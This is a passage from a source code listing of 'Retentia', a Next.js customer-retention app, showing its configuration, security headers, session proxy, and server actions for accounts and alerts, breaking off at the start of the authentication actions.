<!-- kicker: Retentia · Engineering Documentation -->
<!-- footer: Retentia Source Code Listing -->
<!-- description: Retentia source code listing, companion to the Technical Blueprint -->

# Retentia Source Code Listing

> **Companion to:** *Retentia Technical Blueprint* (Part 4 explains the structure)
> **Snapshot:** working tree of 17 December 2026 (git `283833a` plus the profile-photo route that `.gitignore` currently excludes) · 114 files · 9,435 lines
> **Not included:** tests (`tests/security`), demo/video scripts, generated files, dependencies. Password-like literals are shown as `[redacted]`.

## Contents

| File | Lines |
|---|---|
| `package.json` | 47 |
| `next.config.ts` | 48 |
| `proxy.ts` | 39 |
| `instrumentation.ts` | 20 |
| `tsconfig.json` | 41 |
| `postcss.config.mjs` | 1 |
| `app/actions/accounts.ts` | 228 |
| `app/actions/alerts.ts` | 85 |
| `app/actions/auth.ts` | 168 |
| `app/actions/config.ts` | 218 |
| `app/actions/import.ts` | 184 |
| `app/actions/org.ts` | 362 |
| `app/actions/platform.ts` | 235 |
| `app/actions/profile.ts` | 115 |
| `app/api/accounts/export/route.ts` | 29 |
| `app/api/digest/export/route.ts` | 24 |
| `app/api/template/route.ts` | 36 |
| `app/globals.css` | 42 |
| `app/layout.tsx` | 16 |
| `app/login/login-form.tsx` | 36 |
| `app/login/page.tsx` | 36 |
| `app/mfa/mfa-form.tsx` | 27 |
| `app/mfa/page.tsx` | 59 |
| `app/page.tsx` | 10 |
| `app/platform/audit/page.tsx` | 30 |
| `app/platform/layout.tsx` | 35 |
| `app/platform/page.tsx` | 72 |
| `app/platform/settings/page.tsx` | 35 |
| `app/platform/tenants/[id]/page.tsx` | 155 |
| `app/session-expired/route.ts` | 16 |
| `app/set-password/page.tsx` | 28 |
| `app/set-password/set-password-form.tsx` | 31 |
| `app/uploads/avatars/[file]/route.ts` | 29 |
| `app/w/accounts/[id]/page.tsx` | 312 |
| `app/w/accounts/page.tsx` | 174 |
| `app/w/admin/audit/page.tsx` | 24 |
| `app/w/admin/import/page.tsx` | 21 |
| `app/w/admin/metrics/page.tsx` | 38 |
| `app/w/admin/org/page.tsx` | 133 |
| `app/w/admin/rules/page.tsx` | 51 |
| `app/w/admin/settings/page.tsx` | 35 |
| `app/w/admin/users/[id]/page.tsx` | 135 |
| `app/w/admin/users/page.tsx` | 84 |
| `app/w/alerts/page.tsx` | 57 |
| `app/w/dashboard/page.tsx` | 293 |
| `app/w/digest/page.tsx` | 97 |
| `app/w/layout.tsx` | 91 |
| `app/w/page.tsx` | 119 |
| `app/w/profile/page.tsx` | 69 |
| `components/account-modal.tsx` | 187 |
| `components/alert-actions.tsx` | 51 |
| `components/alerts-table.tsx` | 58 |
| `components/audit-table.tsx` | 42 |
| `components/avatar-picker.tsx` | 81 |
| `components/avatar.tsx` | 61 |
| `components/BrandLogo.tsx` | 53 |
| `components/bulk-reassign.tsx` | 48 |
| `components/charts.tsx` | 192 |
| `components/country-select.tsx` | 18 |
| `components/filter-bar.tsx` | 67 |
| `components/forms.tsx` | 101 |
| `components/importer.tsx` | 410 |
| `components/inline-metric.tsx` | 44 |
| `components/metric-form.tsx` | 38 |
| `components/metric-input.tsx` | 27 |
| `components/metric-row.tsx` | 41 |
| `components/nav-link.tsx` | 16 |
| `components/plan-seat-fields.tsx` | 41 |
| `components/print-button.tsx` | 21 |
| `components/rule-builder.tsx` | 181 |
| `components/rule-row.tsx` | 30 |
| `components/ui.tsx` | 54 |
| `lib/accounts.ts` | 41 |
| `lib/alert-shared.ts` | 46 |
| `lib/alerts.ts` | 127 |
| `lib/audit.ts` | 32 |
| `lib/auth.ts` | 202 |
| `lib/avatars.ts` | 26 |
| `lib/bu.ts` | 68 |
| `lib/categories.ts` | 36 |
| `lib/constants.ts` | 4 |
| `lib/countries.ts` | 115 |
| `lib/dates.ts` | 97 |
| `lib/db.ts` | 199 |
| `lib/digest.ts` | 106 |
| `lib/hierarchy-shared.ts` | 23 |
| `lib/hierarchy.ts` | 92 |
| `lib/login-guard.ts` | 107 |
| `lib/metric-utils.ts` | 189 |
| `lib/password-policy.ts` | 20 |
| `lib/plans.ts` | 18 |
| `lib/queries.ts` | 131 |
| `lib/renewal-sync.ts` | 70 |
| `lib/renewal.ts` | 28 |
| `lib/retention.ts` | 126 |
| `lib/schema.sql` | 245 |
| `lib/scope.ts` | 73 |
| `lib/scoring.ts` | 217 |
| `lib/session-config.ts` | 36 |
| `lib/status.ts` | 30 |
| `lib/tenant-setup.ts` | 63 |
| `lib/text-input.ts` | 53 |
| `lib/totp.ts` | 57 |
| `lib/types.ts` | 79 |
| `lib/xlsx-server.ts` | 36 |
| `scripts/init-db.mjs` | 48 |
| `scripts/seed-demo.mjs` | 151 |
| `scripts/backup.mjs` | 102 |
| `scripts/restore-test.mjs` | 60 |
| `scripts/restore.mjs` | 36 |
| `scripts/recover-superadmin.mjs` | 66 |
| `scripts/Recover-Super-Admin.cmd` | 3 |
| `scripts/recover-superadmin.ps1` | 26 |
| `scripts/reset-superadmin-mfa.mjs` | 19 |


## Part 1: Root configuration

### package.json

47 lines

```json
{
  "name": "retentia",
  "version": "0.1.0",
  "private": true,
  "scripts": {
    "dev": "next dev",
    "build": "next build",
    "start": "next start",
    "typecheck": "tsc --noEmit",
    "db:init": "node scripts/init-db.mjs",
    "db:reset": "node scripts/init-db.mjs --reset",
    "db:backup": "node scripts/backup.mjs",
    "db:restore-test": "node scripts/restore-test.mjs",
    "demo:seed": "node scripts/seed-demo.mjs",
    "demo:video": "node scripts/make-demo-video.mjs",
    "demo:video:v2": "node scripts/make-demo-video-v2.mjs",
    "demo:reel": "node scripts/make-reel-9x16.mjs"
  },
  "engines": {
    "node": ">=20.9.0"
  },
  "dependencies": {
    "@e965/xlsx": "^0.20.3",
    "bcryptjs": "^3.0.3",
    "better-sqlite3": "^12.11.1",
    "next": "^16.5.1",
    "react": "^19.3.1",
    "react-dom": "^19.3.1",
    "server-only": "^0.0.1"
  },
  "devDependencies": {
    "@tailwindcss/postcss": "^4.3.5",
    "@types/better-sqlite3": "^9.6.0",
    "@types/node": "^22.20.7",
    "@types/react": "^19.3.3",
    "@types/react-dom": "^19.3.0",
    "ffmpeg-static": "^5.3.0",
    "msedge-tts": "^2.1.1",
    "playwright": "^1.65.2",
    "tailwindcss": "^4.3.5",
    "typescript": "^5.9.3"
  },
  "allowScripts": {
    "better-sqlite3@12.11.1": true,
    "ffmpeg-static@5.3.0": true
  }
}
```

### next.config.ts

48 lines

```ts
import type { NextConfig } from "next";

const isDev = process.env.NODE_ENV === "development";

/**
 * Browser security headers on every response (H6).
 * - CSP: only this site's own scripts, styles, images and connections; no framing by other sites.
 *   'unsafe-inline' is needed by Next.js's inline bootstrap scripts without per-request nonces;
 *   dev mode additionally needs 'unsafe-eval' and the hot-reload websocket.
 * - HSTS is ignored by browsers over plain http (localhost), and enforced once served over HTTPS.
 * - upgrade-insecure-requests only when RETENTIA_HTTPS=1 (so a plain-http pilot on a LAN still works).
 */
const csp = [
  "default-src 'self'",
  `script-src 'self' 'unsafe-inline'${isDev ? " 'unsafe-eval'" : ""}`,
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' blob: data:",
  "font-src 'self' data:",
  `connect-src 'self'${isDev ? " ws: wss:" : ""}`,
  "object-src 'none'",
  "base-uri 'self'",
  "form-action 'self'",
  "frame-ancestors 'none'",
  ...(process.env.RETENTIA_HTTPS === "1" ? ["upgrade-insecure-requests"] : []),
].join("; ");

const securityHeaders = [
  { key: "Content-Security-Policy", value: csp },
  { key: "X-Frame-Options", value: "DENY" },
  { key: "Strict-Transport-Security", value: "max-age=31536000; includeSubDomains" },
  { key: "Referrer-Policy", value: "strict-origin-when-cross-origin" },
  { key: "X-Content-Type-Options", value: "nosniff" },
  { key: "Permissions-Policy", value: "camera=(), microphone=(), geolocation=(), payment=(), usb=(), interest-cohort=()" },
  { key: "Cross-Origin-Opener-Policy", value: "same-origin" },
];

const nextConfig: NextConfig = {
  serverExternalPackages: ["better-sqlite3"],
  poweredByHeader: false,
  experimental: {
    serverActions: { bodySizeLimit: "20mb" },
  },
  async headers() {
    return [{ source: "/:path*", headers: securityHeaders }];
  },
};

export default nextConfig;
```

### proxy.ts

39 lines

```ts
// Next.js 16 renamed the `middleware.ts` convention to `proxy.ts`; this is the app's request gate.
// - No session cookie  -> /login (or /session-expired when the user had signed in this browser session)
// - Session cookie     -> pass through and slide the cookie's 10-minute maxAge
// Authoritative validation (DB row, last_activity, impersonation) happens in lib/auth.ts getCtx().
import { NextResponse, type NextRequest } from "next/server";
import {
  LOGIN_PATH, SESSION_COOKIE, SESSION_EXPIRED_PATH, SESSION_MARKER_COOKIE, sessionCookieOptions,
} from "./lib/session-config";

const PUBLIC_PATHS = [LOGIN_PATH, SESSION_EXPIRED_PATH];

export function proxy(request: NextRequest) {
  const { pathname } = request.nextUrl;
  const token = request.cookies.get(SESSION_COOKIE)?.value;

  const isPublic = PUBLIC_PATHS.some((p) => pathname === p || pathname.startsWith(p + "/"));
  const isAction = request.headers.has("next-action");
  // Server Action POSTs and API routes answer for themselves (actions redirect, APIs return 401).
  const selfGuarded = isAction || pathname.startsWith("/api/");

  if (!token && !isPublic && !selfGuarded) {
    const hadSession = request.cookies.has(SESSION_MARKER_COOKIE);
    return NextResponse.redirect(new URL(hadSession ? SESSION_EXPIRED_PATH : LOGIN_PATH, request.url));
  }

  const res = NextResponse.next();
  // Sliding window: every active request pushes the cookie expiry out another 10 minutes.
  // Not on public pages or Server Actions: those may be setting or clearing the cookie themselves
  // (sign-in, sign-out, session-expired), and the action's own getCtx() slides the DB record.
  if (token && !isPublic && !isAction) res.cookies.set(SESSION_COOKIE, token, sessionCookieOptions());
  return res;
}

export const config = {
  matcher: [
    // everything except Next internals and static files
    "/((?!_next/static|_next/image|favicon.ico|.*\\.(?:png|jpg|jpeg|gif|svg|ico|webp|css|js|map|txt|xml|woff2?)$).*)",
  ],
};
```

### instrumentation.ts

20 lines

```ts
// Runs once when the server starts (Next.js instrumentation hook).
// OBS-0009: checks every hour for suspended companies whose retention period has passed.
export async function register() {
  if (process.env.NEXT_RUNTIME !== "nodejs" || process.env.RETENTIA_RETENTION_SCHEDULE === "off") return;
  const g = globalThis as { __retentiaRetention?: boolean };
  if (g.__retentiaRetention) return;
  g.__retentiaRetention = true;
  const { runRetention } = await import("./lib/retention");
  const tick = () => {
    try {
      const r = runRetention();
      if (r.purged.length || r.failed.length) console.log(`[retention] deleted: ${r.purged.join(", ") || "none"}; failed: ${r.failed.join(", ") || "none"}`);
    } catch (e) {
      console.error("[retention] check failed:", e);
    }
  };
  const everyMs = Math.max(10_000, Number(process.env.RETENTIA_RETENTION_INTERVAL_MS || 60 * 60_000));
  setTimeout(tick, 30_000).unref?.();
  setInterval(tick, everyMs).unref?.();
}
```

### tsconfig.json

41 lines

```json
{
  "compilerOptions": {
    "target": "ES2022",
    "lib": [
      "dom",
      "dom.iterable",
      "esnext"
    ],
    "allowJs": false,
    "skipLibCheck": true,
    "strict": true,
    "noEmit": true,
    "esModuleInterop": true,
    "module": "esnext",
    "moduleResolution": "bundler",
    "resolveJsonModule": true,
    "isolatedModules": true,
    "jsx": "react-jsx",
    "incremental": true,
    "plugins": [
      {
        "name": "next"
      }
    ],
    "paths": {
      "@/*": [
        "./*"
      ]
    }
  },
  "include": [
    "next-env.d.ts",
    "**/*.ts",
    "**/*.tsx",
    ".next/types/**/*.ts",
    ".next/dev/types/**/*.ts"
  ],
  "exclude": [
    "node_modules"
  ]
}
```

### postcss.config.mjs

1 lines

```js
export default { plugins: { "@tailwindcss/postcss": {} } };
```

## Part 2: app/

### app/actions/accounts.ts

228 lines

```ts
"use server";
import { revalidatePath } from "next/cache";
import { redirect } from "next/navigation";
import { db, tx } from "@/lib/db";
import { requireTenant, requireTenantAdmin } from "@/lib/auth";
import { audit } from "@/lib/audit";
import { assignableOwners, canManageAccounts, canSeeAccount } from "@/lib/scope";
import { canEditMetric, tenantMetrics, writeMetricValue } from "@/lib/accounts";
import { recalcAccount, rescoreMessage, rescoreTenant } from "@/lib/scoring";
import { renewalDrivenDate, syncRenewalCountdown } from "@/lib/renewal-sync";
import { RENEWAL_DRIVEN_MSG } from "@/lib/renewal";
import type { Account, ActionResult } from "@/lib/types";
import { assertValidParent, type ParentRef } from "@/lib/hierarchy";
import { cleanLabel } from "@/lib/hierarchy-shared";
import { fieldLengthError, formulaError } from "@/lib/text-input";
import { parseCalendarDate } from "@/lib/dates";

const str = (fd: FormData, k: string) => String(fd.get(k) ?? "").trim();
const accName = (t: number, id: number) => (db().prepare("SELECT name FROM accounts WHERE id = ? AND tenant_id = ?").get(id, t) as { name: string } | undefined)?.name ?? `#${id}`;

function nm(table: "users" | "business_units", id: number | null) {
  if (id == null) return "—";
  return (db().prepare(`SELECT name FROM ${table} WHERE id = ?`).get(id) as { name: string } | undefined)?.name ?? `#${id}`;
}

/** Renewal date as a calendar date (never through local time, which saved dates a day early in India). */
function normDate(s: string): string | null {
  if (!s) return null;
  const r = parseCalendarDate(s);
  if ("error" in r) throw new Error(`Renewal date: ${r.error}.`);
  return r.date;
}

/** Create (accountId = null) or edit an account incl. metric values. */
export async function saveAccountAction(accountId: number | null, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenant();
  const t = ctx.tenant.id;
  const manage = canManageAccounts(ctx);
  let existing: Account | undefined;
  if (accountId) {
    existing = db().prepare("SELECT * FROM accounts WHERE id = ? AND tenant_id = ?").get(accountId, t) as Account | undefined;
    if (!existing || !canSeeAccount(ctx, accountId)) return { error: "Account not found." };
  } else if (!manage) {
    return { error: "Only Company Admins and people leaders can create accounts." };
  }
  const changes: string[] = [];
  const cascaded: { id: number; name: string }[] = [];
  let id = accountId ?? 0;
  try {
    tx(() => {
      if (manage) {
        const name = str(fd, "name");
        if (!name) throw new Error("Account name is required.");
        if (name !== existing?.name) { const fe = formulaError("Account name", name); if (fe) throw new Error(fe + "."); }
        // ---- customer Parent / Child hierarchy (only when the form carries it) ----
        let parentId = existing?.parent_account_id ?? null;
        let dimension = existing?.child_dimension_type ?? null;
        let segment = existing?.child_segment_label ?? null;
        let parent: ParentRef | null = null;
        if (fd.has("hierarchy_role")) {
          const role = str(fd, "hierarchy_role");
          if (role === "child") {
            const pRaw = str(fd, "parent_account_id");
            if (!pRaw) throw new Error("Choose the Parent account for this Child account.");
            parentId = Number(pRaw);
            if (parentId !== existing?.parent_account_id && !canSeeAccount(ctx, parentId)) throw new Error("Parent account not found in this company.");
            segment = cleanLabel(fd.get("child_segment_label"));
            if (segment && segment !== existing?.child_segment_label) { const fe = formulaError("Child segment", segment); if (fe) throw new Error(fe + "."); }
            dimension = null;
          } else {
            parentId = null;
            segment = null;
            dimension = cleanLabel(fd.get("child_dimension_type"), 40);
          }
        }
        parent = assertValidParent(t, existing?.id ?? null, parentId);

        const ownerRaw = str(fd, "owner_id");
        const ownerId = ownerRaw ? Number(ownerRaw) : null;
        // a Child may keep the CSM inherited from its Parent even if that person is outside the actor's team
        if (ownerId !== null && !assignableOwners(ctx).some((o) => o.id === ownerId) && ownerId !== existing?.owner_id && ownerId !== parent?.owner_id)
          throw new Error("You can only assign owners within your team.");
        if (ownerId !== null && !db().prepare("SELECT 1 FROM users WHERE id = ? AND tenant_id = ?").get(ownerId, t)) throw new Error("Invalid owner.");
        const buRaw = str(fd, "bu_id");
        const buId = buRaw ? Number(buRaw) : null;
        if (buId !== null && !db().prepare("SELECT 1 FROM business_units WHERE id = ? AND tenant_id = ?").get(buId, t)) throw new Error("Invalid business unit.");
        const renewal = normDate(str(fd, "renewal_date"));
        const dup = db().prepare("SELECT id FROM accounts WHERE tenant_id = ? AND name = ? AND id != ?").get(t, name, id) as { id: number } | undefined;
        if (dup) throw new Error(`An account named "${name}" already exists.`);
        if (!existing) {
          id = Number(db().prepare(
            "INSERT INTO accounts (tenant_id, name, owner_id, bu_id, renewal_date, parent_account_id, child_dimension_type, child_segment_label) VALUES (?,?,?,?,?,?,?,?)"
          ).run(t, name, ownerId, buId, renewal, parentId, dimension, segment).lastInsertRowid);
          changes.push(parent
            ? `Created as Child of ${parent.name}${segment ? ` (${segment})` : ""}; CSM ${nm("users", ownerId)}${ownerId === parent.owner_id ? " (inherited from Parent)" : " (exception to Parent CSM)"}`
            : `Created account`);
        } else {
          db().prepare(
            `UPDATE accounts SET name = ?, owner_id = ?, bu_id = ?, renewal_date = ?, parent_account_id = ?, child_dimension_type = ?, child_segment_label = ?,
             updated_at = datetime('now') WHERE id = ? AND tenant_id = ?`
          ).run(name, ownerId, buId, renewal, parentId, dimension, segment, id, t);
          if (existing.name !== name) changes.push(`Name: ${existing.name} → ${name}`);
          if (existing.owner_id !== ownerId) changes.push(`Owner: ${nm("users", existing.owner_id)} → ${nm("users", ownerId)}`);
          if (existing.bu_id !== buId) changes.push(`Internal Business Unit: ${nm("business_units", existing.bu_id)} → ${nm("business_units", buId)}`);
          if (existing.renewal_date !== renewal) changes.push(`Renewal date: ${existing.renewal_date ?? "—"} → ${renewal ?? "—"}`);
          if (existing.parent_account_id !== parentId)
            changes.push(`Parent account: ${existing.parent_account_id ? accName(t, existing.parent_account_id) : "— (top-level)"} → ${parent ? parent.name : "— (top-level)"}`);
          if ((existing.child_segment_label ?? null) !== segment) changes.push(`Child segment: ${existing.child_segment_label ?? "—"} → ${segment ?? "—"}`);
          if ((existing.child_dimension_type ?? null) !== dimension) changes.push(`Children categorized by: ${existing.child_dimension_type ?? "—"} → ${dimension ?? "—"}`);
          // Parent CSM reassigned: optionally carry children that shared the old CSM; exception CSMs are left alone
          if (existing.owner_id !== ownerId && str(fd, "cascade_children") === "1") {
            const kids = db().prepare("SELECT id, name FROM accounts WHERE tenant_id = ? AND parent_account_id = ? AND owner_id IS ?")
              .all(t, id, existing.owner_id) as { id: number; name: string }[];
            for (const k of kids) {
              db().prepare("UPDATE accounts SET owner_id = ?, updated_at = datetime('now') WHERE id = ? AND tenant_id = ?").run(ownerId, k.id, t);
              cascaded.push(k);
            }
            if (kids.length) changes.push(`Also moved ${kids.length} child account(s) sharing the old CSM to ${nm("users", ownerId)}`);
          }
        }
      }
      for (const m of tenantMetrics(t)) {
        const key = `metric_${m.id}`;
        if (!fd.has(key) || !canEditMetric(ctx, m)) continue;
        if (renewalDrivenDate(t, id, m.id)) continue; // counted from the Renewal Date (synced below), never typed over
        const c = writeMetricValue(t, id, m, fd.get(key), ctx.user.id, "manual");
        if (c) changes.push(c);
      }
    });
  } catch (e) {
    return { error: (e as Error).message };
  }
  if (changes.length) {
    syncRenewalCountdown(t, [id]); // Days to Renewal follows the renewal date
    recalcAccount(t, id);
    audit(ctx, "company", existing ? "account.update" : "account.create", changes.join("; "), { accountId: id });
    const newOwner = (db().prepare("SELECT owner_id FROM accounts WHERE id = ?").get(id) as { owner_id: number | null }).owner_id;
    for (const k of cascaded)
      audit(ctx, "company", "account.update", `Owner: ${nm("users", existing?.owner_id ?? null)} → ${nm("users", newOwner)} (followed Parent account CSM change)`, { accountId: k.id });
  }
  revalidatePath("/w", "layout");
  if (!existing) redirect(`/w/accounts/${id}`);
  return { ok: changes.length ? `Saved ${changes.length} change(s). Score recalculated.` : "No changes." };
}

/** Inline single-metric update from Account Detail. */
export async function updateMetricInlineAction(accountId: number, metricId: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenant();
  const t = ctx.tenant.id;
  if (!canSeeAccount(ctx, accountId)) return { error: "Account not found." };
  const m = tenantMetrics(t).find((x) => x.id === metricId);
  if (!m) return { error: "Metric not found." };
  if (!canEditMetric(ctx, m)) return { error: `${m.name} is updated via data import / admin only.` };
  if (renewalDrivenDate(t, accountId, m.id)) return { error: RENEWAL_DRIVEN_MSG };
  let change: string | null;
  try {
    change = writeMetricValue(t, accountId, m, fd.get("value"), ctx.user.id, "manual");
  } catch (e) {
    return { error: (e as Error).message };
  }
  const note = str(fd, "note");
  if (change || note) {
    syncRenewalCountdown(t, [accountId]);
    recalcAccount(t, accountId);
    audit(ctx, "company", "account.metric.update", change ? (note ? `${change} — note: ${note}` : change) : `${m.name} confirmed unchanged — note: ${note}`, { accountId });
  }
  revalidatePath("/w", "layout");
  return { ok: change ? "Updated." : "Confirmed (no change)." };
}

export async function deleteAccountAction(accountId: number) {
  const ctx = await requireTenantAdmin();
  const a = db().prepare("SELECT name FROM accounts WHERE id = ? AND tenant_id = ?").get(accountId, ctx.tenant.id) as { name: string } | undefined;
  if (!a) return;
  db().prepare("DELETE FROM accounts WHERE id = ? AND tenant_id = ?").run(accountId, ctx.tenant.id);
  audit(ctx, "company", "account.delete", { name: a.name });
  revalidatePath("/w", "layout");
  redirect("/w/accounts");
}

export async function recalcAllAction(_: ActionResult): Promise<ActionResult> {
  const ctx = await requireTenantAdmin();
  const r = await rescoreTenant(ctx.tenant.id); // in slices: other companies keep working meanwhile
  audit(ctx, "company", "scores.recalculate_all", { accounts: r.count });
  revalidatePath("/w", "layout");
  return { ok: r.background ? `Recalculated: ${rescoreMessage(r)}` : `Recalculated ${r.count} account(s).` };
}

/**
 * Downsizing / restructuring (OBS-0007): reassign several selected accounts to one owner at once.
 * Same rules as editing one account: the actor must manage accounts, see each one, and may only
 * assign owners in their own team (Company Admins: anyone active).
 */
export async function bulkReassignAccountsAction(_: ActionResult, fd: FormData): Promise<ActionResult> {
  const ctx = await requireTenant();
  if (!canManageAccounts(ctx)) return { error: "You don't have permission to reassign accounts." };
  const t = ctx.tenant.id;
  const ids = [...new Set(fd.getAll("ids").map((v) => Number(v)).filter((n) => Number.isInteger(n) && n > 0))];
  if (!ids.length) return { error: "Tick the accounts to reassign first." };
  if (ids.length > 5000) return { error: "Reassign at most 5,000 accounts at a time." };
  const ownerId = Number(str(fd, "owner_id"));
  if (!assignableOwners(ctx).some((o) => o.id === ownerId)) return { error: "Choose a new owner from your team." };
  if (ids.some((id) => !canSeeAccount(ctx, id))) return { error: "Some of the selected accounts are outside your view." };
  const cascade = str(fd, "cascade_children") === "1";
  const moved: { id: number; from: number | null }[] = [];
  tx(() => {
    const get = db().prepare("SELECT id, owner_id FROM accounts WHERE id = ? AND tenant_id = ?");
    const set = db().prepare("UPDATE accounts SET owner_id = ?, updated_at = datetime('now') WHERE id = ? AND tenant_id = ?");
    const kids = db().prepare("SELECT id, owner_id FROM accounts WHERE tenant_id = ? AND parent_account_id = ? AND owner_id IS ?");
    const done = new Set<number>();
    for (const id of ids) {
      const a = get.get(id, t) as { id: number; owner_id: number | null } | undefined;
      if (!a || done.has(id)) continue;
      if (a.owner_id !== ownerId) { set.run(ownerId, id, t); moved.push({ id, from: a.owner_id }); }
      done.add(id);
      if (cascade) for (const k of kids.all(t, id, a.owner_id) as { id: number; owner_id: number | null }[]) {
        if (done.has(k.id) || k.owner_id === ownerId) continue;
        set.run(ownerId, k.id, t); moved.push({ id: k.id, from: k.owner_id }); done.add(k.id);
      }
    }
  });
  const to = nm("users", ownerId);
  for (const m of moved) audit(ctx, "company", "account.update", `Owner: ${nm("users", m.from)} → ${to} (bulk reassignment)`, { accountId: m.id });
  revalidatePath("/w", "layout");
  return { ok: moved.length ? `Reassigned ${moved.length} account(s) to ${to}.` : `Nothing to change: they already belong to ${to}.` };
}
```

### app/actions/alerts.ts

85 lines

```ts
"use server";
import { revalidatePath } from "next/cache";
import { db } from "@/lib/db";
import { requireTenant, type TenantCtx } from "@/lib/auth";
import { canSeeAccount } from "@/lib/scope";
import { audit } from "@/lib/audit";
import { addDays, todayIn } from "@/lib/dates";
import { fieldLengthError } from "@/lib/text-input";
import { ALERT_NOTES_MAX, RESOLUTION_TYPES, SUPPRESS_MAX_DAYS, SUPPRESS_REASONS, type Alert, type AlertStatus } from "@/lib/alert-shared";
import type { ActionResult } from "@/lib/types";

const str = (fd: FormData | undefined, k: string) => String(fd?.get(k) ?? "").trim();
const LIMITS = { notes: ALERT_NOTES_MAX };

/** The alert, only when it is in the user's company AND on an account the user can see. */
function load(ctx: TenantCtx, id: number): Alert | null {
  if (!Number.isInteger(id)) return null;
  const a = db().prepare("SELECT * FROM alerts WHERE id = ? AND tenant_id = ?").get(id, ctx.tenant.id) as Alert | undefined;
  return a && canSeeAccount(ctx, a.account_id) ? a : null;
}

function done(ctx: TenantCtx, a: Alert, action: string, details: Record<string, unknown>, ok: string): ActionResult {
  audit(ctx, "company", action, { alert: a.id, rule: a.rule_name, ...details }, { accountId: a.account_id });
  revalidatePath("/w", "layout");
  return { ok };
}

const wrongState = (a: Alert, allowed: AlertStatus[]) => !allowed.includes(a.status);

export async function acknowledgeAlertAction(id: number, _: ActionResult, _fd?: FormData): Promise<ActionResult> {
  const ctx = await requireTenant();
  const a = load(ctx, id);
  if (!a) return { error: "Alert not found." };
  if (wrongState(a, ["open"])) return { error: `This alert is ${a.status}; only an open alert can be acknowledged.` };
  db().prepare("UPDATE alerts SET status = 'acknowledged', acknowledged_at = datetime('now'), acknowledged_by = ?, updated_at = datetime('now') WHERE id = ? AND tenant_id = ?")
    .run(ctx.user.id, a.id, ctx.tenant.id);
  return done(ctx, a, "alert.acknowledge", {}, "Acknowledged.");
}

export async function resolveAlertAction(id: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd, LIMITS); if (tooLong) return { error: tooLong }; }
  const ctx = await requireTenant();
  const a = load(ctx, id);
  if (!a) return { error: "Alert not found." };
  if (wrongState(a, ["open", "acknowledged", "suppressed"])) return { error: `This alert is already ${a.status}.` };
  const type = str(fd, "resolution_type"), notes = str(fd, "notes");
  if (!(RESOLUTION_TYPES as readonly string[]).includes(type)) return { error: "Choose how the alert was resolved." };
  if (!notes) return { error: "Add a note: what was done, or why it is closed." };
  db().prepare(
    `UPDATE alerts SET status = 'resolved', resolved_at = datetime('now'), resolved_by = ?, resolution_type = ?, resolution_notes = ?,
       auto_closed = 0, updated_at = datetime('now') WHERE id = ? AND tenant_id = ?`
  ).run(ctx.user.id, type, notes, a.id, ctx.tenant.id);
  return done(ctx, a, "alert.resolve", { resolution: type, notes }, `Resolved (${type}).`);
}

export async function suppressAlertAction(id: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd, LIMITS); if (tooLong) return { error: tooLong }; }
  const ctx = await requireTenant();
  const a = load(ctx, id);
  if (!a) return { error: "Alert not found." };
  if (wrongState(a, ["open", "acknowledged"])) return { error: `This alert is ${a.status}; only an open or acknowledged alert can be suppressed.` };
  const reason = str(fd, "reason"), notes = str(fd, "notes"), until = str(fd, "until");
  if (!(SUPPRESS_REASONS as readonly string[]).includes(reason)) return { error: "Choose a reason for suppressing." };
  if (!notes) return { error: "Add a note explaining the suppression." };
  const today = todayIn();
  if (until && (!/^\d{4}-\d{2}-\d{2}$/.test(until) || until < today || until > addDays(today, SUPPRESS_MAX_DAYS)))
    return { error: `"Suppress until" must be a date from today up to ${SUPPRESS_MAX_DAYS} days ahead, or left empty (until the rule stops firing).` };
  db().prepare(
    `UPDATE alerts SET status = 'suppressed', suppressed_at = datetime('now'), suppressed_by = ?, suppression_reason = ?, suppression_notes = ?,
       suppressed_until = ?, updated_at = datetime('now') WHERE id = ? AND tenant_id = ?`
  ).run(ctx.user.id, reason, notes, until || null, a.id, ctx.tenant.id);
  return done(ctx, a, "alert.suppress", { reason, notes, until: until || "until it clears" }, until ? `Suppressed until ${until}.` : "Suppressed until the rule stops firing.");
}

export async function reopenAlertAction(id: number, _: ActionResult, _fd?: FormData): Promise<ActionResult> {
  const ctx = await requireTenant();
  const a = load(ctx, id);
  if (!a) return { error: "Alert not found." };
  if (wrongState(a, ["resolved", "suppressed"])) return { error: `This alert is already ${a.status}.` };
  if (a.rule_id != null && db().prepare("SELECT 1 FROM alerts WHERE account_id = ? AND rule_id = ? AND status IN ('open','acknowledged') AND id != ?").get(a.account_id, a.rule_id, a.id))
    return { error: "A newer alert for this rule is already open on this account." };
  db().prepare("UPDATE alerts SET status = 'open', acknowledged_at = NULL, acknowledged_by = NULL, auto_closed = 0, updated_at = datetime('now') WHERE id = ? AND tenant_id = ?")
    .run(a.id, ctx.tenant.id);
  return done(ctx, a, "alert.reopen", { was: a.status }, "Reopened.");
}
```

### app/actions/auth.ts

168 lines

```ts
"use server";
import { redirect } from "next/navigation";
import { db } from "@/lib/db";
import {
  createSession, destroySession, getCtx, getPendingSession, hashPassword, invalidateSessionToken, isPublishedPassword, requireCtx,
  setImpersonation, setSessionStage, STAGE_PATH, verifyPassword,
} from "@/lib/auth";
import { verifyTotp } from "@/lib/totp";
import { fieldLengthError } from "@/lib/text-input";
import { audit } from "@/lib/audit";
import { auditLogin, clientInfo, LOGIN_LIMITS, lockedMinutes, recordFailure, recordSuccess } from "@/lib/login-guard";
import { passwordPolicyError } from "@/lib/password-policy";
import type { ActionResult, Tenant, User } from "@/lib/types";

export type LoginResult = { error?: string; redirectTo?: string } | null;

const INVALID_LOGIN = "Invalid email or password. Please try again.";
const lockMessage = (min: number) =>
  `Too many failed sign-in attempts. For your security, sign-in is paused for ${min} minute${min === 1 ? "" : "s"}. Try again then, or ask a Company Admin or the platform Super Admin to unlock you sooner.`;
/** bcrypt hash of a random throw-away value, compared against for unknown e-mails (equal timing) */
const DUMMY_HASH = "[redacted bcrypt hash]";
const lookupUser = (email: string) => db().prepare("SELECT * FROM users WHERE lower(email) = ?").get(email) as User | undefined;

/**
 * Returns the destination instead of calling redirect(): the login form performs a hard
 * navigation to it, so the very next request carries the fresh session cookie and the button
 * can never be left on "Signing in…" by a stalled client-side transition.
 */
